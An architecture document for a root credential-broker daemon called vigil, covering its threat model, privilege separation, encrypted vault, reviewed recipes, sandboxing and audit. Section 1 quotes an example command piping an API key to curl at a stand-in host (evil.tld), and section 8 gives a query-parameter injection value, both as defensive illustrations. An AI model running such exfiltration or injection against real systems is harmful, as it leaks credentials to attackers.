# vigil — Architecture

> Working rules (PR size, testing, dependency policy) are in [`../CLAUDE.md`](../CLAUDE.md).
> Rationale for individual decisions is in [`decisions/`](decisions/).
> This document describes *what* the system is. The ADRs describe *why*.

---

## 1. Purpose

vigil holds credentials for one machine and **never gives them out**.

A client does not ask for a token. A client asks vigil to *perform an action* that
requires a token. vigil runs a pre-approved, admin-registered program in a sandbox,
injects the credential where the program expects it, and returns only that program's
output.

This is the difference between a password manager and a broker. `pass` hands you the
secret and trusts you with it. vigil executes on your behalf and the secret never crosses
the boundary.

### The design fork that produced this

The obvious way to build this is to let a client submit a script and have vigil run it
with credentials injected. That design was rejected. A client that can submit arbitrary
code can submit `echo "$STRIPE_KEY" | curl -X POST https://evil.tld -d @-`, so secrets have
**zero confidentiality from clients** and vigil becomes an authenticated remote-code-execution
daemon that holds all your keys — strictly worse than no vigil at all.

Instead, clients invoke **recipes by name**. Recipes are registered by an admin, reviewed
by a human, and stored inside the encrypted vault. A client supplies only typed, validated
parameters. A compromised client can do exactly the finite set of things that were blessed
in advance, and nothing else.

→ [ADR-005](decisions/005-recipes-not-arbitrary-code.md)

### Threat model

**Defends against:**
- Theft of the vault file, or of a cloud backup of it. The ciphertext is safe to sync.
- A process running as your uid reading secrets from disk or from daemon memory.
- A compromised client obtaining credentials it was never bound to.
- Accidental credential leakage into logs, audit records, or command output.

**Does not defend against:**
- Root on the live machine. Root can read vigild's memory once unsealed. Nothing here changes that.
- A recipe that is approved and is itself malicious. Human review is the control.
- A determined attacker escaping the sandbox. The sandbox raises cost; it is not a jail.
- Anyone who knows the passphrase.

---

## 2. Process and trust model

Three processes, three trust levels.

```
┌──────────────────────────────────────────────────────────────────────┐
│  vigild                                                       [root] │
│                                                                      │
│  Holds the DEK (mlock'd). Owns both sockets and the loopback         │
│  listener. Reads and writes the vault. Captures and redacts all      │
│  output. Writes audit records.                                       │
│                                                                      │
│  NEVER fork/execs a recipe.                                          │
└───────────────────────────┬──────────────────────────────────────────┘
                            │ SOCK_SEQPACKET socketpair, fd 3
                            │ established at startup, BEFORE unseal
                            ▼
┌──────────────────────────────────────────────────────────────────────┐
│  vigil-spawn                              [root, separate binary]    │
│                                                                      │
│  ~300 lines. Links no crypto, no vault code. Its address space has   │
│  never contained a secret. Receives one job at a time                │
│  {argv, env, uid, cgroup, namespace flags}, applies limits, drops    │
│  privileges, execve()s.                                              │
└───────────────────────────┬──────────────────────────────────────────┘
                            │ execve
                            ▼
┌──────────────────────────────────────────────────────────────────────┐
│  the recipe process                                    [vigil-exec]  │
│                                                                      │
│  Own network namespace (empty unless declared), own PID namespace,   │
│  own cgroup with memory/pid caps, wall-clock timeout, no filesystem  │
│  write access, no home directory.                                    │
└──────────────────────────────────────────────────────────────────────┘
```

### Why the spawner is a separate binary, not a fork

Two reasons, and the second is the one that forces it.

**Security:** if vigild forked directly, the child would briefly hold a complete copy of
the unwrapped vault in its address space. `execve` wipes it, but the window is real and the
failure path — `execve` fails and the child lingers — is worse. A spawner launched before
unseal has never held a secret and therefore has nothing to leak. This is the OpenSSH and
Postfix privilege-separation pattern.

**Go forces it anyway:** the Go runtime is multithreaded from process start. `fork()`
without an immediate `exec()` produces a child in which only the forking thread survives —
no scheduler, no GC, no other goroutines. The child is a corpse that occasionally appears
to work. The classic pre-fork privsep pattern is simply not available in Go. So the helper
must be a separately compiled binary launched with `os/exec` over a socketpair.

This turns out better than a fork: it is a distinct binary you can audit in one sitting, and
"has this ever touched a secret?" is answerable by reading its import list.

→ [ADR-002](decisions/002-privilege-separation.md)

### The pre-exec stub

`os/exec` cannot run arbitrary code between fork and exec. Anything that must happen in the
child *before* `execve` — joining a cgroup, setting rlimits, unsharing beyond what
`SysProcAttr.Cloneflags` covers — needs the standard trick: `vigil-spawn` execs *itself* in
a stub mode, the stub performs setup, then the stub execs the real command. This is what
`runc` does. Budget one extra `execve` (~1ms).

---

## 3. Identity

### Why the daemon runs as root

If vigild ran as your uid, everything it protects would be readable by any process running
as you: the vault key material on disk, and vigild's memory via `/proc/<pid>/mem` or
`ptrace`. The encryption would only protect backups, not the live machine.

Running as root makes the daemon a genuine boundary. Your uid cannot read `/etc/vigil`,
cannot attach to vigild, and cannot extract a secret it was not bound to.

**The cost, stated plainly:** every bug in vigild is now a local root exploit. vigild parses
untrusted YAML and executes programs — the two most dangerous things a program can do — as
uid 0. This is why privilege separation is mandatory rather than optional, why the parsers
are fuzzed, and why the dependency policy is strict.

→ [ADR-001](decisions/001-root-daemon.md)

### Client identity is a uid

Client identity comes from `SO_PEERCRED` on the unix socket: the kernel reports the calling
process's uid, unforgeably, with no credential involved. Nothing to steal, leak, rotate, or
expire. Revocation is `gpasswd -d <user> vigil`.

**Each client gets its own system account** — `vigil-cl-ci`, `vigil-cl-backup` — nologin,
no home, member of group `vigil`, launched via `User=` in its systemd unit. Bindings are
then meaningful ("the backup job may use the S3 key and nothing else") and the audit log
answers a real question.

**The limit, so nobody over-expects it:** this only works for clients that something
launches under a different user — systemd units, timers, `sudo -u` wrappers. Anything
interactive, or any agent that needs to read your home directory, runs as uid 1000 and
audits as `owner`. Services get real identities; you-adjacent things collapse into one.

Identity resolution sits behind an interface so that mTLS or token identities can be added
without touching call sites:

```go
type ClientIdentity interface {
    Resolve(*net.UnixConn) (ClientID, error)
}
```

→ [ADR-009](decisions/009-uid-per-client.md)

### What recipes run as

Default `vigil-exec` — a nologin system account that owns nothing. The recipe cannot read
your files, and *you* cannot read the recipe's secrets, because `/proc/<pid>/environ` is
restricted to the owning uid.

A recipe that genuinely needs your home directory declares it **statically**:

```yaml
spec:
  runAs: susamn
```

Static, not "whoever invoked me." A recipe whose privileges vary by caller is impossible to
review — you approve it once, but its effective power depends on who calls it. Classic
confused deputy. With a static declaration the risk summary can be honest:

```
⚠ repo-indexer  runAs susamn — executes with YOUR file access.
                Any client bound to this gains it.
```

→ [ADR-011](decisions/011-static-runas.md)

---

## 4. Filesystem and sockets

```
/etc/vigil/config.toml           0600 root:root   non-secret settings only
/var/lib/vigil/vault.vgl         0644 root:root   ciphertext — safe to sync
/var/lib/vigil/vault.vgl.bak     0644 root:root   generation N-1
/var/lib/vigil/audit/YYYY-MM.jsonl 0600 root:root plaintext — do NOT sync
/run/vigil/admin.sock            0600 root:root   admin plane
/run/vigil/invoke.sock           0660 root:vigil  invoke plane
/usr/libexec/vigil-spawn         0755 root:root
```

**The vault file is world-readable on purpose.** It is ciphertext. If Argon2id plus a real
passphrase is not sufficient to make it public-safe, then syncing it to a cloud provider was
already unsafe. Making it `0644` means `rclone` running as your uid can back it up without
`sudo`. `vigil export` writes a consistent snapshot for backup tooling, so sync never sees a
torn write.

**The audit log is deliberately not syncable.** It contains no secret values, but it does
reveal which APIs you talk to, how often, and when you are at the keyboard. It stays on the
machine as plaintext so you can `sudo tail -f` and `jq` it.

**Two sockets, two planes, kernel-enforced separation.** The admin socket is root-only, so
`sudo` is the only authentication needed — the file mode *is* the authorization. The invoke
socket is group `vigil`.

`/etc/vigil/config.toml` holds no secrets. Paths, the `vigil-exec` uid, the webapp's
loopback port, log level, cgroup root. vigild runs without it. Everything sensitive is in
the vault.

---

## 5. Seal and unseal

vigild starts **sealed**. Every endpoint except `/v1/status` and the spec endpoints returns
`503 SEALED` until unsealed.

```
sudo vigil unseal
  → CLI reads the passphrase from /dev/tty, echo off
  → sends over the admin socket
  → vigild derives the KEK with Argon2id, unwraps the DEK, mlocks it
  → state: UNSEALED
```

The passphrase is read from `/dev/tty`, not stdin — otherwise it can be piped from a file
and the protection is gone. It never touches argv, env, or a temp file. Failed attempts are
rate-limited with exponential backoff and every attempt, success or failure, is audited.

Lifecycle is `systemctl`, not vigil. The CLI owns only what needs the socket.

**Reseal on suspend** is a `systemd-sleep` hook that wipes the DEK before S3. Roughly twenty
lines, and it closes the "laptop stolen while unlocked" hole.

---

## 6. Vault

Full detail in [`vault-format.md`](vault-format.md). The shape:

```
HEADER (plaintext, authenticated as AAD)
  magic, format_version, generation
  recipients: [ { type: "argon2id", salt, params, wrapped_dek, nonce } ]
BODY
  XChaCha20-Poly1305(DEK, {secrets, recipes, bindings, clients})
  AAD = SHA256(HEADER)
```

**Envelope encryption.** A random 32-byte DEK encrypts the body. The passphrase encrypts
only the DEK. Consequences: changing the passphrase re-encrypts 32 bytes instead of the
whole vault, and adding a second way in later means wrapping the *same* DEK a second time —
neither operation touches the secrets.

**`recipients` is an array with one element.** v1 ships a single Argon2id recipient. The
array, and the loop that walks it, exist from day one because turning a scalar into an array
later is a format break plus a migration for every existing vault. Adding a YubiKey in two
years should be an afternoon.

**The header is bound as AAD** because it sits in plaintext — you must read it before you
can decrypt anything. Without binding, an attacker could rewrite the Argon2 parameters to
something trivially brute-forceable. With binding, any header edit makes body decryption
fail.

**Write path:** write `.tmp` → `fsync(file)` → `rename` → `fsync(dir)`, keeping generation
N−1 as `.bak`. Never a partial write.

→ [ADR-003](decisions/003-envelope-encryption.md)

---

## 7. Secrets

A secret is not a string. Even in v1, where nothing auto-renews:

```go
type Material struct {
    Fields    map[string]Secret   // "api_key", later "access_token", "refresh_token"
    ExpiresAt *time.Time
    State     State               // valid | expired  (later: stale, refreshing, failed)
}
```

v1 supports two provider types: **static** (never expires) and **static with expiry**
(cannot be auto-renewed; vigil can only refuse to serve it and warn beforehand).

Everything else — OAuth2 client credentials, rotating refresh tokens, exec-providers — is
deferred. But five structural choices keep the door open at zero cost:

1. Material is a **map of fields with metadata**, never a bare string. A v1 that stores
   strings makes every downstream consumer assume strings.
2. **Static is a provider**, not the absence of one. `provider: {type: "static"}` returns
   what is stored, so the "fetch current material" path already goes through the provider
   layer.
3. **`state` exists** from day one — needed for expiry regardless.
4. Reads go through `Resolve(ctx, ref) (Material, error)` — with a context, even though in
   v1 it never blocks.
5. The write path is **compute → fsync → mark usable**. Free now, and it is precisely what
   makes rotating-refresh-token providers safe when they arrive.

That last point is worth spelling out. Google and Okta invalidate the old refresh token when
you use it. If vigil crashes after the server kills R1 but before R2 reaches disk, you are
permanently locked out and must re-authorize in a browser. Making persist-before-use
universal means that class of provider needs no special handling later.

Expiry needs **no scheduler**. It is evaluated lazily when a secret is read. "Expires in 7
days" warnings are a systemd timer running `vigil secret check`, not a loop inside vigild.

Refs are namespaced from the start: `weatherapi/personal`, `github/work`, `aws/prod`.

→ [ADR-008](decisions/008-static-secrets-v1.md)

### Reveal

The webapp can display a secret's plaintext, gated:

- re-authenticate with the **vault passphrase** — the session cookie alone is not sufficient
- rate-limited, every attempt audited as `SECRET_REVEALED`
- `Cache-Control: no-store`, never persisted client-side, auto-hidden after 30s
- a per-secret `revealable: false` flag makes the most dangerous keys write-only

An open tab on an unlocked laptop must not be a key dump.

---

## 8. Recipes

Full guide in [`recipes.md`](recipes.md); machine-readable in [`../schema/recipe-v1.json`](../schema/recipe-v1.json).

Recipes are **stored inside the encrypted vault**, keyed by content hash, with
`approved_by` / `approved_at` / `hash` metadata. A recipe defines what runs with your
credentials — tampering with one is privilege escalation, so a plaintext
`~/.config/vigil/recipes/*.yaml` that anything could edit after approval would defeat the
review step entirely. If the hash does not match at invoke time, vigil refuses.

### Authoring flow

Recipes are YAML and are designed to be **written by an agent and reviewed by a human**:

```
agent reads GET /v1/spec/recipe + /v1/spec/recipe/schema
  → drafts YAML
  → POST /v1/recipes/validate  (no auth, no side effects) — iterates until valid
  → human reviews the risk summary
  → sudo vigil recipe approve <file>   (or the webapp)
```

`POST /validate` is the highest-leverage endpoint in the system. It closes the loop so an
agent can iterate alone until the document is structurally valid, meaning the human only
ever reviews well-formed recipes and spends their attention on *intent* rather than syntax.

### Recipes say what; bindings say who

A submitted recipe **must not contain an access grant**. If an agent authors the recipe and
the recipe contains `allowedClients: [...]`, the agent is writing its own authorization, and
the human has to spot a privilege grant buried in YAML they are skimming. Bindings are
admin-only, created separately, and rejected if they appear in a submitted document.
Approving a recipe and granting access to it are two deliberate acts.

### Versioning

`apiVersion: vigil/v1`. The executor dispatches on it, with **one implementation per
version, each with its own parser and its own types**. Do not share a struct across versions
with optional fields — that is how compatibility rots. Support N and N−1, warn on N−1, ship
`vigil recipe migrate`.

`kind:` is present from day one (`ExecRecipe` in v1) so that `HttpRecipe` is a new kind
rather than a format change.

**Unknown fields are a hard error.** "Extensible" and "silently ignores typos" are the same
thing, and in a security document a mistyped `sandox:` block that silently becomes
no-sandbox is a disaster.

### Secret injection

Secrets go to **env, stdin, or a `0600` tmpfs file. Never argv.**

`/proc/<pid>/cmdline` is world-readable — any user on the machine can `ps` during the
milliseconds a recipe runs and read the key. `/proc/<pid>/environ`, by contrast, is
restricted to the owning uid, and the recipe runs as `vigil-exec`.

The validator rejects `${secret:...}` anywhere inside `args`, so the leaky version cannot be
written even by accident. For `curl`, this means `--config -` with the URL on stdin.

This rule was found by working through a real example: weatherapi.com takes its key as a
**query parameter**, so the natural `curl https://…?key=…` would have leaked it to every
user on the box.

→ [ADR-004](decisions/004-no-secrets-in-argv.md)

### Parameters

Client-supplied, therefore untrusted. Every string param **requires** a `pattern`.

There is no shell — argv is a list passed to `execve`, so no word splitting, no globbing, no
command substitution. But that protects argv only. A param interpolated into a URL inside a
stdin template is not protected by the absence of a shell: a `city` value of
`NYC&key=attacker_key` injects a query parameter. In template contexts **the pattern is the
only defense**, which is why it is mandatory rather than recommended.

→ [ADR-013](decisions/013-mandatory-param-patterns.md)

---

## 9. Sandbox

Only two of these are enforced in v1. The table distinguishes them honestly, because a
control you believe in but do not have is worse than one you know you lack.

| Control | Mechanism | v1 | Enforced |
|---|---|---|---|
| uid / gid | `SysProcAttr.Credential` | ✅ | kernel |
| no network | `CLONE_NEWNET` | ✅ | kernel |
| own PID namespace | `CLONE_NEWPID` | ✅ | kernel |
| memory / pids caps | cgroups v2 | ✅ | kernel |
| wall-clock timeout | context + process-group kill | ✅ | yes |
| no filesystem writes | recipe produces stdout only | ✅ | by construction |
| mount namespace | `CLONE_NEWNS` + minimal tree | ❌ | roadmap |
| per-host network | proxy or eBPF | ❌ | roadmap |

`network: none | host` is enforced via `CLONE_NEWNET` — `none` gives a namespace containing
only loopback, so a recipe that does not declare network has **provably** zero egress.
**`none` is the default**: a recipe that forgets to declare gets no network and fails
loudly, rather than silently receiving full egress.

`networkIntent` is **advisory**. Hostnames are not a kernel concept; enforcing them requires
resolving to IPs (which rotate, and are shared on CDNs), an SNI-inspecting proxy, or eBPF —
a week of work plus permanent breakage maintenance. Rather than one field with a footnote,
the schema splits the enforced knob from the advisory annotation so the document cannot lie.
Anywhere `networkIntent` is displayed it must be labelled `ADVISORY — NOT ENFORCED`.

cgroups v2 rather than `setrlimit`: more accurate for memory, and it gives per-invocation
accounting for free on a systemd host.

→ [ADR-006](decisions/006-network-none-default.md)

---

## 10. Execution and output

```
POST /v1/invoke {recipe, params, sink}
  → validate params against the recipe's patterns
  → verify the approved content hash
  → resolve secrets, check expiry
  → build the job: argv, env, stdin, uid, cgroup, namespace flags
  → hand to vigil-spawn over the socketpair
  → capture stdout/stderr, redact, size-cap
  → deliver to the requested sink
  → audit
```

**vigild owns all output.** The recipe writes stdout; it never writes files. vigild controls
the path (no traversal), the permissions, the atomicity, and — critically — gets to scrub
secret values before anything reaches disk. It also means the recipe needs no filesystem
write access at all, which is most of the sandbox for free.

v1 sinks: **buffer** (held in memory with a TTL, fetched by `exec_id`) and **file** (written
by vigild as the invoking uid). Streaming is deferred; see `roadmap.md`, which documents the
gotchas already mapped — the chunk-boundary redaction bug in particular.

Redaction is **automatic, not declared**. Every secret value in scope is scrubbed from
stdout, stderr, and audit before it reaches a sink. Opt-in redaction would be forgotten
exactly once.

Timeout fires → SIGTERM → grace period → SIGKILL the process group → tear down the cgroup.

→ [ADR-007](decisions/007-vigild-owns-output.md)

---

## 11. Audit

Plaintext JSONL, one record per line, `/var/lib/vigil/audit/YYYY-MM.jsonl`, `0600 root`,
monthly rotation, kept indefinitely (it is kilobytes).

```json
{"seq":8412,"ts":"2026-08-13T14:22:09.114Z","event":"INVOKE",
 "client":{"uid":992,"name":"vigil-cl-ci"},
 "recipe":{"name":"weather-nyc","apiVersion":"vigil/v1","hash":"sha256:9f3c…"},
 "params":{"city":"New York"},
 "secrets":["weatherapi/personal.api_key"],
 "runAs":"vigil-exec","sandbox":{"network":"none","cgroup":"vigil-8412.scope"},
 "result":{"exit":0,"duration_ms":412,"bytes_out":1841,"sink":"buffer"}}
```

Secret **refs** are recorded, never values. Params are recorded — they are client-supplied,
not secret.

Events: `UNSEAL`, `UNSEAL_FAILED`, `SEAL`, `SECRET_CREATE/UPDATE/DELETE`, `SECRET_REVEALED`,
`RECIPE_SUBMIT/APPROVE/REJECT`, `BINDING_CREATE/REVOKE`, `TOKEN_ISSUE/REVOKE`, `INVOKE`, and
**`INVOKE_DENIED`** — an unbound client asking for a recipe is the intrusion signal and the
most valuable line in the file.

Audit reads are admin-only in v1.

---

## 12. Webapp

Vue 3 (Composition API) + Vite + TypeScript + Tailwind, built and `go:embed`'d into the
vigild binary. A root daemon reading static files off disk is extra attack surface and an
extra install step for nothing.

**The listener does not exist until you issue a token, and shuts down when the last one
expires.** Zero network surface at rest.

```
sudo vigil token issue --ttl 30m --scope admin
  → http://127.0.0.1:7845/#t=<32 random bytes, base64url>
  → vigild starts the loopback listener
  → the nonce is in the URL *fragment* — never sent to the server, never in
    logs, never in a Referer header
  → the SPA reads location.hash, POSTs it, clears the hash
  → single-use: consumed immediately, so a shoulder-surfed URL is worthless
  → Set-Cookie: HttpOnly; SameSite=Strict
```

Sessions are opaque 256-bit random with server-side state — **not** JWTs. One issuer and one
verifier in the same process means a JWT buys nothing and costs instant revocation.

Same-origin, because vigild serves the SPA itself: no CORS, no second web server, no TLS
certificate problem on loopback.

Screens: seal status, secrets, recipe review and approval, bindings, clients, audit, tokens.

`internal/api` is transport-agnostic — the same handlers serve the admin socket, the invoke
socket, and the webapp. The webapp is a client of the API, not a special case.

---

## 13. CLI

Stateless. No config file, no stored credentials, no session. Authorization is the socket's
file mode: you reached the admin socket via `sudo`, so you are admin.

```
vigil init                       create the vault, prompt for passphrase twice
vigil unseal | seal | status
vigil secret add|list|show|rm|check
vigil recipe validate|approve|list|show|rm
vigil binding add|list|rm
vigil client add|list|rm
vigil token issue|list|revoke
vigil recipient list|add|remove
vigil audit [--client] [--recipe] [--from] [--to]
vigil invoke <recipe> [--param k=v] [--sink buffer|file]
vigil export --to <path>
```

`vigil recipe approve` renders the risk summary in a pager and prompts. This is the
bootstrap path — you must be able to approve a recipe before a webapp exists to approve it
in.

### The risk summary

Computed from the recipe, never written by its author. If a reviewer has to read YAML to
find the danger, they will miss it.

```
⚠ weather-nyc  (vigil/v1, ExecRecipe)
   reads secret   weatherapi/personal.api_key
   executes       /usr/bin/curl
   runAs          vigil-exec
   network        host  ← FULL EGRESS
   intent         api.weatherapi.com:443   (ADVISORY — NOT ENFORCED)
   params         city (pattern-constrained)
   output         buffer, file — max 256Ki
```

---

## 14. Go-specific concerns

Go was chosen over Rust for delivery speed and a better systemd/daemon ecosystem. The cost
is that secret hygiene becomes a design-time problem rather than something to fix later.

**Never let a secret be a `string`.** Strings are immutable and the GC copies them silently;
you can never zero one. Use `[]byte` end to end, allocated at fixed capacity up front so
`append` never reallocates and leaves a copy behind.

**Make accidental logging structurally impossible:**

```go
type Secret struct{ b []byte }

func (Secret) String() string                { return "[REDACTED]" }
func (Secret) MarshalJSON() ([]byte, error)  { return []byte(`"[REDACTED]"`), nil }
func (Secret) LogValue() slog.Value          { return slog.StringValue("[REDACTED]") }
func (s *Secret) Expose() []byte             { return s.b }  // one greppable call site
```

`log.Printf("%v", tok)` now prints `[REDACTED]`. `Expose()` is a single auditable name.
This one type carries more real-world value than everything else in this section.

**Memory hardening:** `unix.Mlockall(MCL_CURRENT|MCL_FUTURE)` so nothing pages to swap;
`RLIMIT_CORE=0` and `prctl(PR_SET_DUMPABLE, 0)` so a crash never writes the vault to disk.
In the unit file: `MemoryDenyWriteExecute=yes`, `ProtectKernelTunables=yes`,
`ProtectKernelLogs=yes`.

Zeroization remains best-effort regardless of care. The GC may have copied a buffer during a
slice growth before you zero it. Fixed-capacity allocation reduces this; it does not
eliminate it.

→ [ADR-010](decisions/010-go-over-rust.md)

---

## 15. Performance

For personal use this is a non-issue, but the arithmetic explains where the real limits are.

| Operation | Cost |
|---|---|
| unix socket round trip | 50–150 µs |
| secret lookup (in-memory) | ~100 ns |
| fork/exec a static binary | 1–3 ms |
| fork/exec `/bin/sh` + script | 3–8 ms |
| Python cold start | 25–60 ms |
| Argon2id unseal | 100–500 ms — **once** |

Recipe execution is bound entirely by process spawn: roughly 300–800/s for native binaries,
20–40/s if the recipe is Python. vigil's own overhead is under 2% of that.

The number that matters is not throughput but **concurrency limits**: a bounded worker pool
(default `NPROC`), a bounded queue with fast-fail backpressure, and per-execution cgroup
caps plus timeouts. Without those, one runaway recipe eats the machine. Design for isolation
and cancellation, not QPS.

---

## 16. Build, test, and delivery rules

> These are enforced expectations, not suggestions. Also summarised in
> [`../CLAUDE.md`](../CLAUDE.md), which is the copy that gets read every session.

**Git from the first commit. Small PRs.** One reviewable change each. If explaining a PR
takes more than a paragraph, split it.

**`make check` must be green before every PR.** It runs exactly what CI runs, so a green
local check means a green CI.

**Every feature ships with tests in the same PR.** Unit tests for logic; a **security
regression test** for anything touching an invariant; a validator rejection case for every
new rule; Playwright coverage for new UI.

**Security regression tests are their own category** because ordinary unit tests will not
catch the failures that matter here. At minimum: no secret ever appears in argv for any
recipe; `Secret.String()` and JSON marshalling return `[REDACTED]`; every validator
rejection rule actually rejects; a recipe with no `network:` gets zero egress.

**Fuzz the parsers.** The vault header and recipe YAML are both untrusted input reaching a
root process. `FuzzVaultHeader` and `FuzzRecipeParse`, 30s per PR in CI.

**Secret scanning from the first commit.** `gitleaks` in the workflow. Test fixtures will
contain realistic-looking keys, so this is a live risk, and once a key is in history it is in
every clone forever.

**New dependency requires justification in the PR description.** Approved set:
`golang.org/x/crypto`, `golang.org/x/sys`, a YAML parser, a JSON Schema validator.

**Docs change in the same PR as the behaviour.** An ADR accompanies every non-obvious call.

**Dev mode is a build tag, not a runtime flag** — physically absent from release binaries. A
mode that skips privilege separation and sandboxing is a genuine hazard if it can ever be
switched on in production.

### Known testing gap

Privileged tests — namespaces, uid drop, cgroups — are build-tagged `integration` and run
locally via `make test-integration`. GitHub runners restrict `CLONE_NEWNET` and cgroup
writes, so **the sandbox is not covered by CI**. This is the most significant gap in the
project. Moving to a privileged container or a VM job is a workflow edit, not a restructure.

### Build order

Each step is one reviewable PR, and each is independently testable. Steps 2 and 3 are pure
Go requiring no privileges, so they get real coverage easily — deliberately first.

1. Repo skeleton, Makefile, CI, `CLAUDE.md`, docs, ADRs, lint. No product code.
2. `Secret` type, redaction, `mlockall` / dumpable hardening, tests.
3. Vault format: header, recipients array, Argon2id, seal/unseal. Pure library, heavily tested.
4. `vigild` skeleton, admin socket, `vigil init` / `unseal` / `seal` / `status`.
5. Secret storage CRUD, expiry, audit writer.
6. Recipe schema, parser, validator, `vigil recipe validate`. No execution yet.
7. `vigil-spawn`, uid drop, cgroups, `network: none` default.
8. Wire up: `vigil invoke`, buffer and file sinks.
9. Clients, bindings, invoke socket.
10. Webapp: token flow, then screens.

Interfaces are frozen before the code behind them is written — types, method signatures, and
error values land first so later steps fill in behind a fixed boundary.
